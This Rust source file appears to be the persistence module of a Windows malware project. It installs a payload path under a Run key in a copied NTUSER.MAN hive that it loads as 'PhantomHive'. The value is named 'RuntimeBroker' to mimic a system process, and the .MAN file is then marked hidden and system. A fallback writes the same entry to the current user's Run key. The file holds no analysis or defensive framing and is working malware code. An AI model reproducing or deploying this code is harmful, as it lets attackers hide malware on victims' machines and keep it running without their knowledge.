use crate::utils::win32;
use windows_sys::Win32::System::Registry::*;

pub fn install(payload_path: &str) -> bool {
    let profile = std::env::var("USERPROFILE").unwrap_or_default();
    let man_path = format!("{}\\NTUSER.MAN", profile);
    let dat_path = format!("{}\\NTUSER.DAT", profile);

    win32::enable_privilege("SeBackupPrivilege");
    win32::enable_privilege("SeRestorePrivilege");

    if std::path::Path::new(&dat_path).exists()
        && !std::path::Path::new(&man_path).exists()
    {
        let _ = std::fs::copy(&dat_path, &man_path);
    }

    let hive_name = "PhantomHive";
    let hive_w = win32::to_wstring(&man_path);
    let name_w = win32::to_wstring(hive_name);

    unsafe {
        if RegLoadKeyW(HKEY_USERS, name_w.as_ptr(), hive_w.as_ptr()) == 0 {
            let run_path = format!(
                "{}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                hive_name
            );
            let run_w = win32::to_wstring(&run_path);
            let mut run_key: HKEY = 0;
            RegCreateKeyExW(
                HKEY_USERS,
                run_w.as_ptr(),
                0,
                std::ptr::null(),
                0,
                KEY_ALL_ACCESS,
                std::ptr::null(),
                &mut run_key,
                std::ptr::null_mut(),
            );
            if run_key != 0 {
                let vn = win32::to_wstring("RuntimeBroker");
                let vd: Vec<u16> = payload_path
                    .encode_utf16()
                    .chain(std::iter::once(0))
                    .collect();
                RegSetValueExW(
                    run_key,
                    vn.as_ptr(),
                    0,
                    REG_SZ,
                    vd.as_ptr() as _,
                    (vd.len() * 2) as u32,
                );
                RegCloseKey(run_key);
            }
            RegUnLoadKeyW(HKEY_USERS, name_w.as_ptr());

            let pw = win32::to_wstring(&man_path);
            let attrs = windows_sys::Win32::Storage::FileSystem::GetFileAttributesW(
                pw.as_ptr(),
            );
            if attrs != u32::MAX {
                windows_sys::Win32::Storage::FileSystem::SetFileAttributesW(
                    pw.as_ptr(),
                    attrs | 0x06,
                );
            }
            return true;
        }
    }
    fallback_run(payload_path)
}

fn fallback_run(path: &str) -> bool {
    unsafe {
        let kp =
            win32::to_wstring("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
        let mut key: HKEY = 0;
        if RegOpenKeyExW(HKEY_CURRENT_USER, kp.as_ptr(), 0, KEY_SET_VALUE, &mut key)
            != 0
        {
            return false;
        }
        let vn = win32::to_wstring("RuntimeBroker");
        let vd: Vec<u16> = path.encode_utf16().chain(std::iter::once(0)).collect();
        let ok = RegSetValueExW(
            key,
            vn.as_ptr(),
            0,
            REG_SZ,
            vd.as_ptr() as _,
            (vd.len() * 2) as u32,
        );
        RegCloseKey(key);
        ok == 0
    }
}
